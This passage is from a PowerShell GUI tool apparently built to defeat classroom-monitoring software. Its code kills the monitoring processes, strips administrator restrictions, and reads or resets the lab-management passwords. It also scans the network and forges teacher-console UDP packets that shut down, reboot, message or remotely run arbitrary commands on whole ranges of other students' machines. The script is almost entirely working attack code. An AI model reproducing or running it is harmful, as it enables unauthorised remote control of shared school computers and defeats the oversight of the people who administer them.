        $udp.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::ReuseAddress, $true)
        foreach ($ip in $Ips) {
            try {
                $ep = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Parse($ip), $Port)
                [void]$udp.Send($Packet, $Packet.Length, $ep)
                $sent++
            } catch { Write-Out ("发送到 {0} 失败：{1}" -f $ip, $_.Exception.Message) warn }
            if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }
        }
    } finally { $udp.Close() }
    Write-Out ("已发送 {0} 个包（每个 {1} 字节）到 {2}" -f $sent, $Packet.Length, $Port) ok
    return $sent
}

function Invoke-JiYuCmd {
    param(
        [ValidateSet('shutdown', 'reboot', 'close', 'message', 'run', 'black', 'restore')]
        [string]$Kind = 'shutdown',
        [string]$Teacher = '192.168.1.1',
        [string[]]$Spec = @(),
        [string]$Text = '',
        [uint32]$CountdownSec = 0
    )
    $ips = Expand-TargetSpec $Spec
    if ($ips.Count -eq 0) { Write-Out '没有指定目标（-Targets）' warn; return 0 }
    switch ($Kind) {
        'shutdown' { $pkt = New-DmocPacket -CmdId 0x14 -TeacherIp $Teacher -Countdown $CountdownSec -Force }
        'reboot' { $pkt = New-DmocPacket -CmdId 0x13 -TeacherIp $Teacher -Countdown $CountdownSec -Force }
        'close' { $pkt = New-DmocPacket -CmdId 0x02 -TeacherIp $Teacher -Force }
        'message' { $pkt = New-DmocPacket -CmdId 0x05 -TeacherIp $Teacher -Text $Text }
        'run' {
            # 方括号说明：-Text 是一整条命令；程序路径与参数必须分别写入协议的两个字段。
            $line = if ($null -eq $Text) { '' } else { $Text.Trim() }
            $cmd = $line
            $runArgs = ''
            if ($line.StartsWith('"')) {
                $m = [regex]::Match($line, '^"([^"]+)"\s*(.*)$')
                if ($m.Success) { $cmd = $m.Groups[1].Value; $runArgs = $m.Groups[2].Value }
            } else {
                $m = [regex]::Match($line, '^(.+?\.exe)(?:\s+(.*))?$', [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
                if ($m.Success) { $cmd = $m.Groups[1].Value; $runArgs = $m.Groups[2].Value }
            }
            $pkt = New-DmocPacket -CmdId 0x0F -TeacherIp $Teacher -Text $cmd -Arguments $runArgs
        }
        'black' { $pkt = New-BlackScreenPacket -TeacherIp $Teacher }
        'restore' { $pkt = New-BlackScreenPacket -TeacherIp $Teacher -Restore }
    }
    $port = 4705
    if ($Kind -eq 'black' -or $Kind -eq 'restore') { $port = 5512 }
    Write-Out ("指令 {0} → {1} 台（教师 IP {2}）" -f $Kind, $ips.Count, $Teacher) step
    return (Send-UdpPacket -Ips $ips -Packet $pkt -Port $port)
}

# ══════════════════════════════════════════════════════════════════
#  一次性全流程
# ══════════════════════════════════════════════════════════════════
function Invoke-All {
    $r = Show-EnvReport
    Invoke-DefenseAll | Out-Null
    Show-Pwd | Out-Null
    $alive = Invoke-LanScan
    Write-Section '汇总'
    Write-Out ("S 模式={0}  管理员={1}  在线主机={2}  还原卡迹象={3}" -f $r.SMode, $r.Admin, @($alive).Count, $(if ($r.Restore.Count -gt 0) { '有' } else { '无' })) ok
    return $r
}

# ══════════════════════════════════════════════════════════════════
#  GUI（内存 WinForms，不落地 exe）
# ══════════════════════════════════════════════════════════════════
function Show-LiveGui {
    param([switch]$Probe)
    try {
        Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop
        Add-Type -AssemblyName System.Drawing -ErrorAction Stop
    } catch {
        Write-Out ('无法加载 WinForms：' + $_.Exception.Message) err
        return
    }

    $script:UiLog = $null
    $form = New-Object System.Windows.Forms.Form
    $form.Text = ('JiYuKiller Live v{0} —— 纯 PowerShell 即时版（作者 Rb9-1376）' -f $script:Version)
    $form.Size = New-Object System.Drawing.Size(1080, 720)
    $form.StartPosition = 'CenterScreen'
    $form.MinimumSize = New-Object System.Drawing.Size(900, 600)

    $tabs = New-Object System.Windows.Forms.TabControl
    $tabs.Dock = 'Fill'

    # ---- 页 1：环境 ----
    $p1 = New-Object System.Windows.Forms.TabPage
    $p1.Text = '① 环境'
    $txtEnv = New-Object System.Windows.Forms.RichTextBox
    $txtEnv.Dock = 'Fill'
    $txtEnv.Font = New-Object System.Drawing.Font('Consolas', 10)
    $txtEnv.ReadOnly = $true
    $txtEnv.BackColor = [System.Drawing.Color]::White
    $btnEnv = New-Object System.Windows.Forms.Button
    $btnEnv.Text = '重新体检'
    $btnEnv.Dock = 'Bottom'
    $btnEnv.Height = 34
    $btnEnv.add_Click({
            $r = Get-EnvReport
            $sb = New-Object System.Text.StringBuilder
            [void]$sb.AppendLine('环境体检')
            [void]$sb.AppendLine(('-' * 46))
            [void]$sb.AppendLine(('脚本版本      : ' + $script:Version))
            [void]$sb.AppendLine(('PowerShell    : ' + $r.PSVersion + ' / ' + $r.LangMode))
            [void]$sb.AppendLine(('计算机        : ' + $r.Computer))
            [void]$sb.AppendLine(('系统          : ' + $r.OS + ' (build ' + $r.Build + ')'))
            [void]$sb.AppendLine(('管理员权限    : ' + $(if ($r.Admin) { '是' } else { '否（部分功能受限）' })))
            [void]$sb.AppendLine(('S 模式判定    : ' + $r.SMode))
            [void]$sb.AppendLine(('SkuPolicyRequired : ' + $r.Sku))
            [void]$sb.AppendLine(('SiPolicy.p7b  : ' + $r.SiPolicy))
            [void]$sb.AppendLine(('CiPolicies    : ' + $r.CiCount + ' 个 .cip'))
            if ($r.Restore.Count -gt 0) { [void]$sb.AppendLine(('还原/冰点     : ' + ($r.Restore -join '、'))) } else { [void]$sb.AppendLine('还原/冰点     : 未发现') }
            [void]$sb.AppendLine('')
            if ($r.SMode -eq 'Yes') {
                [void]$sb.AppendLine('这台机器处于 S 模式：exe 装不上也跑不了。')
                [void]$sb.AppendLine('本工具全程内存运行，可直接用下面几页的功能。')
            } else {
                [void]$sb.AppendLine('本机不在 S 模式，第三方程序可以正常执行。')
            }
            $txtEnv.Text = $sb.ToString()
        })
    $p1.Controls.Add($txtEnv)
    $p1.Controls.Add($btnEnv)

    # ---- 页 2：本机防御 ----
    $p2 = New-Object System.Windows.Forms.TabPage
    $p2.Text = '② 本机防御'
    $lst = New-Object System.Windows.Forms.ListView
    $lst.Dock = 'Fill'
    $lst.View = 'Details'
    $lst.FullRowSelect = $true
    [void]$lst.Columns.Add('进程', 160)
    [void]$lst.Columns.Add('PID', 70)
    [void]$lst.Columns.Add('类别', 100)
    [void]$lst.Columns.Add('启动', 90)
    [void]$lst.Columns.Add('路径', 400)
    $flow2 = New-Object System.Windows.Forms.FlowLayoutPanel
    $flow2.Dock = 'Top'
    $flow2.Height = 80
    $flow2.AutoScroll = $true
    function New-Btn([string]$T, [scriptblock]$A) {
        $b = New-Object System.Windows.Forms.Button
        $b.Text = $T
        $b.AutoSize = $true
        $b.Padding = New-Object System.Windows.Forms.Padding(10, 6, 10, 6)
        $b.add_Click($A)
        return $b
    }
    $btnRefresh = New-Btn '刷新进程' {
        $lst.Items.Clear()
        foreach ($t in (Get-TargetProcesses)) {
            $it = New-Object System.Windows.Forms.ListViewItem($t.Name)
            [void]$it.SubItems.Add([string]$t.Id)
            [void]$it.SubItems.Add($t.Kind)
            [void]$it.SubItems.Add($t.Started)
            [void]$it.SubItems.Add($t.Path)
            [void]$lst.Items.Add($it)
        }
    }
    $btnKill = New-Btn '一键解除（杀全部 + 清自启动 + 解限制）' {
        $k = Invoke-KillTargets
        $a = Clear-TargetAutostart
        $l = Clear-ToolLocks
        [System.Windows.Forms.MessageBox]::Show(("已结束进程 {0} 个，清理自启动 {1} 项，解开限制 {2} 处" -f $k, $a, $l), '完成')
        $btnRefresh.PerformClick()
    }
    $btnWin = New-Btn '全屏广播窗口化' {
        $n = Invoke-WindowizeAll
        [System.Windows.Forms.MessageBox]::Show(("已窗口化 {0} 个全屏窗口" -f $n), '完成')
    }
    $btnWinC = New-Btn '容器式窗口化（推荐）' {
        $n = Invoke-WindowizeContainer
        [System.Windows.Forms.MessageBox]::Show(("已容器式窗口化 {0} 个窗口`r`n直接关掉弹出的容器窗口即可还原" -f $n), '完成')
    }
    $btnWinR = New-Btn '还原容器窗口' {
        $n = Invoke-WindowizeContainer -Restore
        [System.Windows.Forms.MessageBox]::Show(("已还原 {0} 个窗口" -f $n), '完成')
    }
    $btnLocks = New-Btn '解开常见限制（regedit/任务管理器/USB）' {
        $n = Clear-ToolLocks
        [System.Windows.Forms.MessageBox]::Show(("已解开 {0} 处限制" -f $n), '完成')
    }
    $btnHosts = New-Btn '写入 hosts 屏蔽' { [void](Set-HostsBlock); [System.Windows.Forms.MessageBox]::Show('已写入（可用同一按钮组里的还原）', '提示') }
    $btnHostsR = New-Btn '还原 hosts' { [void](Set-HostsBlock -Restore) }
    $btnAutoR = New-Btn '还原自启动项' { $n = Clear-TargetAutostart -Restore; [System.Windows.Forms.MessageBox]::Show(("已还原 {0} 项" -f $n), '完成') }
    foreach ($b in @($btnRefresh, $btnKill, $btnWin, $btnWinC, $btnWinR, $btnLocks, $btnHosts, $btnHostsR, $btnAutoR)) { $flow2.Controls.Add($b) }
    $p2.Controls.Add($lst)
    $p2.Controls.Add($flow2)

    # ---- 页 3：密码 ----
    $p3 = New-Object System.Windows.Forms.TabPage
    $p3.Text = '③ 密码'
    $flow3 = New-Object System.Windows.Forms.FlowLayoutPanel
    $flow3.Dock = 'Top'
    $flow3.Height = 190
    $lblDate = New-Object System.Windows.Forms.Label
    $lblDate.Text = '日期：'
    $lblDate.AutoSize = $true
    $lblDate.Padding = New-Object System.Windows.Forms.Padding(6, 9, 0, 0)
    $dt = New-Object System.Windows.Forms.DateTimePicker
    $dt.Format = [System.Windows.Forms.DateTimePickerFormat]::Custom
    $dt.CustomFormat = 'yyyy-MM-dd'
    $dt.Value = Get-Date
    $lblA = New-Object System.Windows.Forms.Label
    $lblA.Text = '计算机名末位字符 A：'
    $lblA.AutoSize = $true
    $lblA.Padding = New-Object System.Windows.Forms.Padding(12, 9, 0, 0)
    $tbA = New-Object System.Windows.Forms.TextBox
    $tbA.Width = 160
    $tbA.Text = ([string](Get-MachineAscii) + ' ' + [char](Get-MachineAscii))
    $txtPwd = New-Object System.Windows.Forms.RichTextBox
    $txtPwd.Dock = 'Fill'
    $txtPwd.Font = New-Object System.Drawing.Font('Consolas', 11)
    $txtPwd.ReadOnly = $true
    $btnCalc = New-Btn '计算小助手临时密码' {
        $a = 0
        $m = [regex]::Match($tbA.Text, '\d+')
        if ($m.Success) { $a = [int]$m.Value } else { $a = Get-MachineAscii }
        $sb = New-Object System.Text.StringBuilder
        [void]$sb.AppendLine(('机房小助手临时密码 —— ' + $dt.Value.ToString('yyyy-MM-dd') + '  (A=' + $a + ' ' + [char]$a + ')'))
        [void]$sb.AppendLine(('-' * 60))
        foreach ($row in (Get-JfglzsSet -Day $dt.Value -AsciiChar $a)) {
            [void]$sb.AppendLine(('{0,-24} {1,-6} {2}' -f $row.Range, $row.Formula, $row.Password))
            [void]$sb.AppendLine(('    ' + $row.Note))
        }
        $txtPwd.Text = $sb.ToString()
    }
    $btnJY = New-Btn '读取极域口令' {
        $hits = Read-JiYuPwd
        $sb = New-Object System.Text.StringBuilder
        [void]$sb.AppendLine('极域电子教室口令')
        [void]$sb.AppendLine(('-' * 60))
        if ($hits.Count -eq 0) { [void]$sb.AppendLine('注册表里没有极域口令（本机可能没装极域）') }
        else { foreach ($h in $hits) { [void]$sb.AppendLine(('{0}  [{1}]  {2} = {3}' -f $h.Kind, $h.Name, $h.Key, $h.Password)) } }
        $txtPwd.Text = $sb.ToString()
    }
    # v3.7.1：主程序本轮真实 10.2+ 密码能力在 S 模式内同名算法同步（纯 PowerShell，不调用 exe）。
    $lblAsPwd = New-Object System.Windows.Forms.Label
    $lblAsPwd.Text = '真实用户密码（zz 核验）：'
    $lblAsPwd.AutoSize = $true
    $lblAsPwd.Padding = New-Object System.Windows.Forms.Padding(10, 9, 0, 0)
    $tbAsPwd = New-Object System.Windows.Forms.TextBox
    $tbAsPwd.Width = 190
    $tbAsPwd.ReadOnly = $true
    $showAs = {
        param($r)
        if ($r.Success) { $tbAsPwd.Text = $r.Password } elseif ($r.Candidate) { $tbAsPwd.Text = '未确认（缓存候选 ' + $r.Candidate + '）' } else { $tbAsPwd.Text = '未确认' }
        $txtPwd.Text = ("机房管理助手 v10.2+ 真实用户密码`r`n" + ('-' * 60) + "`r`n" + $r.Message + "`r`n权威 zz：" + $r.Authority + "`r`n已核验：" + $r.Tested + " 个`r`n`r`n仅 zz 一致的候选才是真实口令；未命中不能证明无其他口令。`r`n写入回读不等于真机验收，须重新打开 about.exe 在退出框实测。")
    }
    $btnAsRead = New-Btn '读取/字典核验真实密码' { & $showAs (Get-JykAssistantPassword -DictionaryPath $tbAsDict.Text) }
    $lblAsDict = New-Object System.Windows.Forms.Label
    $lblAsDict.Text = '字典文件（可选 UTF-8）：'
    $lblAsDict.AutoSize = $true
    $lblAsDict.Padding = New-Object System.Windows.Forms.Padding(10, 9, 0, 0)
    $tbAsDict = New-Object System.Windows.Forms.TextBox
    $tbAsDict.Width = 230
    $btnAsPick = New-Btn '选择字典' {
        $dlg = New-Object System.Windows.Forms.OpenFileDialog
        $dlg.Filter = 'UTF-8 字典 (*.txt)|*.txt|所有文件 (*.*)|*.*'
        if ($dlg.ShowDialog() -eq [System.Windows.Forms.DialogResult]::OK) { $tbAsDict.Text = $dlg.FileName }
    }
    $lblAsNew = New-Object System.Windows.Forms.Label
    $lblAsNew.Text = '新口令：'
    $lblAsNew.AutoSize = $true
    $lblAsNew.Padding = New-Object System.Windows.Forms.Padding(10, 9, 0, 0)
    $tbAsNew = New-Object System.Windows.Forms.TextBox
    $tbAsNew.Width = 190
    $tbAsNew.Text = '114514'
    $btnAsSet = New-Btn '修改为自定义口令并写入 zz+n' {
        try { $r = Set-JykAssistantPassword -Password $tbAsNew.Text; & $showAs $r }
        catch { [System.Windows.Forms.MessageBox]::Show($_.Exception.Message, '口令不合法') }
    }
    $btnAsReset = New-Btn '重置为 114514 并写入 zz+n' {
        $r = Set-JykAssistantPassword -Password '114514'; & $showAs $r
    }
    foreach ($c in @($lblDate, $dt, $lblA, $tbA, $btnCalc, $btnJY, $lblAsPwd, $tbAsPwd, $btnAsRead, $lblAsDict, $tbAsDict, $btnAsPick, $lblAsNew, $tbAsNew, $btnAsSet, $btnAsReset)) { $flow3.Controls.Add($c) }
    $p3.Controls.Add($txtPwd)
    $p3.Controls.Add($flow3)

    # ---- 页 4：扫描 ----
    $p4 = New-Object System.Windows.Forms.TabPage
    $p4.Text = '④ 扫描'
    $flow4 = New-Object System.Windows.Forms.FlowLayoutPanel
    $flow4.Dock = 'Top'
    $flow4.Height = 50
    $lblNet = New-Object System.Windows.Forms.Label
    $lblNet.Text = '网段：'
    $lblNet.AutoSize = $true
    $lblNet.Padding = New-Object System.Windows.Forms.Padding(6, 9, 0, 0)
    $tbNet = New-Object System.Windows.Forms.TextBox
    $tbNet.Width = 260
    $def = Get-LocalSubnets
    if ($def.Count -gt 0) { $tbNet.Text = $def[0] + '.1-254' } else { $tbNet.Text = '192.168.1.1-254' }
    $lstHost = New-Object System.Windows.Forms.ListView
    $lstHost.Dock = 'Fill'
    $lstHost.View = 'Details'
    $lstHost.FullRowSelect = $true
    [void]$lstHost.Columns.Add('IP', 140)
    [void]$lstHost.Columns.Add('MAC', 160)
    [void]$lstHost.Columns.Add('主机名', 240)
    [void]$lstHost.Columns.Add('Ping', 70)
    $btnScan = New-Btn '开始扫描' {
        $lstHost.Items.Clear()
        $alive = Invoke-LanScan -Spec @($tbNet.Text) -Quiet
        foreach ($h in $alive) {
            $it = New-Object System.Windows.Forms.ListViewItem($h.Ip)
            [void]$it.SubItems.Add($h.Mac)
            [void]$it.SubItems.Add($h.Host)
            [void]$it.SubItems.Add($(if ($h.Ping) { '通' } else { 'ARP' }))
            [void]$lstHost.Items.Add($it)
        }
        [System.Windows.Forms.MessageBox]::Show(("在线 {0} 台" -f @($alive).Count), '扫描完成')
    }
    foreach ($c in @($lblNet, $tbNet, $btnScan)) { $flow4.Controls.Add($c) }
    $p4.Controls.Add($lstHost)
    $p4.Controls.Add($flow4)

    # ---- 页 5：极域指令 ----
    $p5 = New-Object System.Windows.Forms.TabPage
    $p5.Text = '⑤ 极域指令'
    $flow5 = New-Object System.Windows.Forms.FlowLayoutPanel
    $flow5.Dock = 'Top'
    $flow5.Height = 150
    $lblT = New-Object System.Windows.Forms.Label
    $lblT.Text = '教师 IP：'
    $lblT.AutoSize = $true
    $lblT.Padding = New-Object System.Windows.Forms.Padding(6, 9, 0, 0)
    $tbT = New-Object System.Windows.Forms.TextBox
    $tbT.Width = 150
    $lblTg = New-Object System.Windows.Forms.Label
    $lblTg.Text = '目标：'
    $lblTg.AutoSize = $true
    $lblTg.Padding = New-Object System.Windows.Forms.Padding(10, 9, 0, 0)
    $tbTg = New-Object System.Windows.Forms.TextBox
    $tbTg.Width = 240
    $lblMsg = New-Object System.Windows.Forms.Label
    $lblMsg.Text = '消息/命令：'
    $lblMsg.AutoSize = $true
    $lblMsg.Padding = New-Object System.Windows.Forms.Padding(10, 9, 0, 0)
    $tbMsg = New-Object System.Windows.Forms.TextBox
    $tbMsg.Width = 320
    $txtLog = New-Object System.Windows.Forms.RichTextBox
    $txtLog.Dock = 'Fill'
    $txtLog.Font = New-Object System.Drawing.Font('Consolas', 10)
    $txtLog.ReadOnly = $true
    $script:UiLog = $txtLog
    $append = {
        param($s)
        if ($script:UiLog) { $script:UiLog.AppendText(('[{0}] {1}' -f (Get-Date -Format 'HH:mm:ss'), $s) + "`r`n") }
    }
    $mk = {
        param([string]$kind, [string]$label)
        New-Btn $label {
            $r = Invoke-JiYuCmd -Kind $kind -Teacher $tbT.Text -Spec @($tbTg.Text) -Text $tbMsg.Text
            if ($script:UiLog) { $script:UiLog.AppendText(('[{0}] {1} → 发送 {2} 台' -f (Get-Date -Format 'HH:mm:ss'), $label, $r) + "`r`n") }
        }
    }
    $bShut = & $mk 'shutdown' '关机'
    $bReb = & $mk 'reboot' '重启'
    $bClose = & $mk 'close' '关闭应用'
    $bMsg = & $mk 'message' '弹消息'
    $bRun = & $mk 'run' '远程运行'
    # 黑屏/恢复帧尚未在真实学生端观察到可逆效果，不从 GUI 提供；仅保留库函数供实验性研究。
    foreach ($c in @($lblT, $tbT, $lblTg, $tbTg, $lblMsg, $tbMsg, $bShut, $bReb, $bClose, $bMsg, $bRun)) { $flow5.Controls.Add($c) }
    $p5.Controls.Add($txtLog)
    $p5.Controls.Add($flow5)

    foreach ($p in @($p1, $p2, $p3, $p4, $p5)) { [void]$tabs.TabPages.Add($p) }
    $form.Controls.Add($tabs)

    $status = New-Object System.Windows.Forms.Label
    $status.Dock = 'Bottom'
    $status.Height = 26
    $status.TextAlign = 'MiddleLeft'
    $status.BackColor = [System.Drawing.Color]::FromArgb(240, 244, 250)
    $r0 = Get-EnvReport
    $status.Text = ('  S 模式：{0}   |   管理员：{1}   |   还原卡：{2}   |   作者 Rb9-1376' -f $r0.SMode, $(if ($r0.Admin) { '是' } else { '否' }), $(if ($r0.Restore.Count -gt 0) { '有' } else { '无' }))
    $form.Controls.Add($status)

    $btnEnv.PerformClick() | Out-Null
    $btnRefresh.PerformClick() | Out-Null
    if ($Probe -or $GuiProbe) {
        $n = $tabs.TabPages.Count
        $form.Dispose()
        Write-Out ("GUI 构建成功：{0} 个页签" -f $n) ok
        return $n
    }
    [void]$form.ShowDialog()
    Write-Out 'GUI 已退出'
}

# ══════════════════════════════════════════════════════════════════
#  主入口
# ══════════════════════════════════════════════════════════════════
function Get-LanguageModeName {
    try { return $ExecutionContext.SessionState.LanguageMode.ToString() } catch { return 'Unknown' }
}

function Invoke-Main {
    param([string]$Act = $Action)
    Setup-Log
    Write-Section ("JiYuKiller Live v{0} —— 纯 PowerShell 即时版（需 FullLanguage）" -f $script:Version)
    Write-Host ("  日志：" + $(if ($script:LogFile) { $script:LogFile } else { '(不可写)' })) -ForegroundColor DarkGray

    # S 模式下 PowerShell 常被 WDAC 压到 ConstrainedLanguage：GUI / Socket 都用不了。
    # 这时不要假装能用，直接告诉用户"去哪台机器上跑"，本机只保留 cmdlet 级功能。
    $lm = Get-LanguageModeName
    $needsFull = @('gui', 'scan', 'shutdown', 'all', 'menu')
    if ($lm -ne 'FullLanguage' -and ($needsFull -contains $Act)) {
        Write-Out ("当前 PowerShell 语言模式：{0}（受限）" -f $lm) warn
        Write-Out '受限模式禁用 Add-Type 与 .NET 网络类型，图形界面 / 端口扫描 / 关机指令都无法工作。' warn
        Write-Out '正确做法：把本脚本放到一台普通 Windows（非 S 模式）的电脑/笔记本上，' 
        Write-Out '         在同一局域网内运行 scan + shutdown，一次操作整个机房 —— 目标机器上什么都不用装。'
        Write-Out '本机仍可用的动作：-Action env | defense | pwd'
        return 3
    }

    switch ($Act) {
        'env' { Show-EnvReport | Out-Null }
        'defense' { Show-EnvReport | Out-Null; Invoke-DefenseAll | Out-Null }
        'pwd' { Show-Pwd | Out-Null }
        'scan' {
            if ($Targets.Count -eq 0) { $r = Invoke-LanScan } else { $r = Invoke-LanScan -Spec $Targets }
            Write-Out ("扫描完成，在线 {0} 台" -f @($r).Count) ok
        }
        'shutdown' {
            if (-not $TeacherIp) { Write-Out '请用 -TeacherIp 指定教师机 IP' err; return 2 }
            if ($Targets.Count -eq 0) { Write-Out '请用 -Targets 指定目标（如 192.168.1.101-120）' err; return 2 }
            $k = if ($Reboot) { 'reboot' } else { 'shutdown' }
            [void](Invoke-JiYuCmd -Kind $k -Teacher $TeacherIp -Spec $Targets -CountdownSec $Countdown)
        }
        'all' { Invoke-All | Out-Null }
        'menu' {
            Show-EnvReport | Out-Null
            Write-Host ''
            Write-Host '  可选操作：' -ForegroundColor Cyan
            Write-Host '   1) 本机防御（杀进程 + 清自启动 + 窗口化）'
            Write-Host '   2) 计算密码 / 读取极域口令'
            Write-Host '   3) 扫描局域网'
            Write-Host '   q) 退出'
            $sel = Read-Host '请选择'
            switch ($sel) {
                '1' { Invoke-DefenseAll | Out-Null }
                '2' { Show-Pwd | Out-Null }
                '3' { Invoke-LanScan | Out-Null }
            }
        }
        default { [void](Show-LiveGui) }
    }
    Write-Host ''
    Write-Out '完成' ok
    if ($script:LogFile) { Write-Host ("  日志：$script:LogFile") -ForegroundColor DarkGray }
    return 0
}

if (-not $LibraryOnly -and $MyInvocation.InvocationName -ne '.') {
    $code = Invoke-Main
    exit $code
}
